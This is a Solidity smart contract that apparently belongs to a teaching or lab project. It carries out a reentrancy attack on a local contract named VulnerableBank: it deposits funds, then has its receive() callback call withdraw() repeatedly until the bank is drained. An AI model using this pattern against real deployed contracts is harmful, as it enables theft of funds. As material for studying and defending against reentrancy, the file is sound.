// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "./VulnerableBank.sol";

contract ReentrancyAttack {
	VulnerableBank public bank;
	address public owner;
	
	constructor(address _bank) {
		bank = VulnerableBank(_bank);
		owner = msg.sender;
	}

	function attack() public payable {
		bank.deposit{value: msg.value}();
		bank.withdraw();
	}

	receive() external payable {
		if (address(bank).balance > 0) {
			bank.withdraw();
		}
	}

	function getBalance() public view returns (uint256) {
		return address(this).balance;
	}
}
